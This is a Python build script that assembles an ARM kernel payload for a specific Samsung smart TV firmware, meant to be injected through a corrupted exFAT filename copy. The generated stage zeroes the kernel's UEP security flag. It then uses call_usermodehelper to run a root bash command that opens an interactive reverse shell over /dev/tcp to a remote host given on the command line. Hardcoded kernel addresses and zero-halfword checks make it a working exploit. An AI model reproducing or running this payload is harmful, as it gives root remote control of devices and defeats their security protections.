#!/usr/bin/env python3
# SPDX-License-Identifier: AGPL-3.0-only
"""Build the compact Kant-S kernel stage that disables UEP and starts a root shell.

Tested target: Samsung UN40N5200AFXZA, T-KTSNAKUC-1350.7, 18_KANTS_FHD,
Linux 4.1.10 (build Tue Jun 18 20:41:02 UTC 2024).

The stage lives in PreInit.ko module slack at 0xbe879b38.  It first sets
the writable kernel UEP flag s_uepStatus (default 0xc05c5cdc) to 0, then calls
call_usermodehelper("/bin/bash", ["bash","-c",cmd], NULL, 0), then parks the
corrupted exFAT worker thread forever.

The generated stage must not contain a zero 16-bit halfword: the exFAT copy
loop stops at a zero halfword inside a crafted name fragment.
"""
import argparse
import os
import re
import shutil
import struct
import subprocess
import tempfile

DEFAULTS = {
    "umh": 0xC0035B34,
    "park": 0xC048C350,
    "coherent": 0xC001C368,
    "uep_status": 0xC05C5CDC,  # s_uepStatus (writable .data; 1 = enabled)
    "scratch": 0xBE879E00,
    "load_addr": 0xBE879B38,
    "save_ip": 0xBE879DC0,
}


def asm_string(s):
    out = s.replace("\\", "\\\\").replace('"', '\\"')
    if "\n" in out or "\r" in out:
        raise SystemExit("command must be a single line")
    return out


def find_tool(base):
    """Locate a GNU ARM binutils tool via ARM_BIN, PATH, or local tools/arm."""
    exe = ".exe" if os.name == "nt" else ""
    names = [base + exe]
    if base.startswith("arm-none-linux-gnueabihf-"):
        suffix = base[len("arm-none-linux-gnueabihf-"):]
        names += ["arm-linux-gnueabihf-" + suffix + exe,
                  "arm-none-eabi-" + suffix + exe]
    env = os.environ.get("ARM_BIN")
    if env:
        for n in names:
            p = os.path.join(env, n)
            if os.path.isfile(p):
                return p
    for n in names:
        p = shutil.which(n)
        if p:
            return p
    here = os.path.dirname(os.path.abspath(__file__))
    for root, dirs, files in os.walk(os.path.join(here, "..", "tools", "arm")):
        for n in names:
            if n in files:
                return os.path.join(root, n)
    raise SystemExit(
        f"could not find {base}; install GNU ARM binutils (e.g. "
        "gcc-arm-linux-gnueabihf / binutils-arm-linux-gnueabihf) or set ARM_BIN")


def emit(host, port, root_script, d):
    shell_port = port + 1
    cmd = (
        f"bash -c '. {root_script}' >/dev/kmsg 2>&1; "
        f"exec 9<>/dev/tcp/{host}/{shell_port} || exit 1; "
        "printf 'KANT-SHELL uid=%s\\n' \"$UID\" >&9; "
        "exec /bin/sh -i <&9 >&9 2>&9"
    )

    def ldaddr(reg, label):
        return (
            f"    movw    {reg}, #:lower16:({label} - _start + {d['load_addr']:#x})\n"
            f"    movt    {reg}, #:upper16:({label} - _start + {d['load_addr']:#x})\n"
        )

    argv_base = d["scratch"] + 0x40
    return f""".syntax unified
.arm
.global _start
.section .text
_start:
    ldr     r4, saved_ip_addr
    ldr     sp, [r4]
    sub     sp, sp, #0x400
    bic     sp, sp, #7
    sub     sp, sp, #0x80

    @ ---- disable kernel UEP: s_uepStatus = 0 (writable .data) ----
    ldr     r0, uep_status_addr
    mov     r1, #1
    sub     r1, r1, #1
    str     r1, [r0]
    add     r1, r0, #4
    ldr     r3, coherent_addr
    blx     r3

    @ ---- call_usermodehelper("/bin/bash", ["bash","-c",cmd], NULL, 0) ----
    movw    r8, #{argv_base & 0xFFFF:#06x}
    movt    r8, #{argv_base >> 16:#06x}
    mov     r11, #1
    sub     r11, r11, #1
{ldaddr('r6', 'path_bash')}    str     r6, [r8, #0x04]
{ldaddr('r6', 'arg_c')}    str     r6, [r8, #0x08]
{ldaddr('r6', 'cmd_sh')}    str     r6, [r8, #0x0c]
    str     r11, [r8, #0x10]
    ldr     r0, [r8, #0x04]
    add     r1, r8, #0x04
    mov     r2, r11
    mov     r3, r11
    ldr     r4, umh_addr
    blx     r4

park_loop:
    movw    r0, #0xffff
    movt    r0, #0x7fff
    ldr     r4, park_addr
    blx     r4
    b       park_loop

path_bash:  .asciz "/bin/bash"
    .balign 4, 0x41
arg_c:      .asciz "-c"
    .balign 4, 0x41
cmd_sh:     .asciz "{asm_string(cmd)}"
    .balign 4, 0x41
    .balign 4, 0x41
saved_ip_addr: .word {d['save_ip']:#010x}
uep_status_addr: .word {d['uep_status']:#010x}
coherent_addr: .word {d['coherent']:#010x}
umh_addr:      .word {d['umh']:#010x}
park_addr:     .word {d['park']:#010x}
"""


def assemble(src_text):
    asm = find_tool("arm-none-linux-gnueabihf-as")
    objcopy = find_tool("arm-none-linux-gnueabihf-objcopy")
    td = tempfile.mkdtemp(prefix="kant-boot-")
    try:
        src = os.path.join(td, "stage.S")
        obj = os.path.join(td, "stage.o")
        out = os.path.join(td, "stage.bin")
        open(src, "w").write(src_text)
        subprocess.run([asm, "-march=armv7-a", src, "-o", obj], check=True)
        subprocess.run([objcopy, "-O", "binary", "-j", ".text", obj, out], check=True)
        return open(out, "rb").read()
    finally:
        shutil.rmtree(td, ignore_errors=True)


def main():
    ap = argparse.ArgumentParser(description=__doc__)
    ap.add_argument("--beacon", required=True, help="PC IP:port; shell connects to port+1")
    ap.add_argument("--out", required=True)
    ap.add_argument("--keep-asm")
    ap.add_argument("--root-script", default="/opt/dsh/root_boot.sh",
                    help="on-TV script sourced as root before the shell connects")
    ap.add_argument("--uep-status", default=hex(DEFAULTS["uep_status"]))
    ap.add_argument("--umh", default=hex(DEFAULTS["umh"]))
    ap.add_argument("--park", default=hex(DEFAULTS["park"]))
    ap.add_argument("--coherent", default=hex(DEFAULTS["coherent"]))
    ap.add_argument("--save-ip", default=hex(DEFAULTS["save_ip"]))
    ap.add_argument("--scratch", default=hex(DEFAULTS["scratch"]))
    ap.add_argument("--load-addr", default=hex(DEFAULTS["load_addr"]))
    a = ap.parse_args()
    host, port_s = a.beacon.rsplit(":", 1)
    if not port_s.isdigit():
        raise SystemExit("--beacon must be IP:PORT")
    if not re.fullmatch(r"[A-Za-z0-9.\-:]+", host):
        raise SystemExit("beacon host contains unsupported characters")
    if not re.fullmatch(r"/[A-Za-z0-9._/\-]+", a.root_script):
        raise SystemExit("--root-script must be a simple absolute path")
    d = dict(DEFAULTS)
    for key in ("umh", "park", "coherent", "uep_status", "save_ip", "scratch", "load_addr"):
        setattr_key = key.replace("_", "-")
        val = getattr(a, key)
        if val != hex(DEFAULTS[key]):
            d[key] = int(val, 0)
    src = emit(host, int(port_s), a.root_script, d)
    if a.keep_asm:
        open(a.keep_asm, "w").write(src)
    blob = assemble(src)
    if len(blob) % 4:
        raise SystemExit(".text length not 4-byte aligned")
    zeros = [i for i in range(0, len(blob), 2)
             if struct.unpack_from("<H", blob, i)[0] == 0]
    if zeros:
        raise SystemExit(f"zero halfwords at {[hex(x) for x in zeros]}")
    if d["load_addr"] + len(blob) > d["scratch"]:
        raise SystemExit(f"payload {len(blob)} bytes overlaps scratch "
                         f"({d['load_addr']+len(blob):#x} > {d['scratch']:#x})")
    open(a.out, "wb").write(blob)
    print(f"wrote {a.out}: {len(blob)} bytes; UEP status var {d['uep_status']:#x}; "
          f"listener port {int(port_s)+1}")


if __name__ == "__main__":
    main()
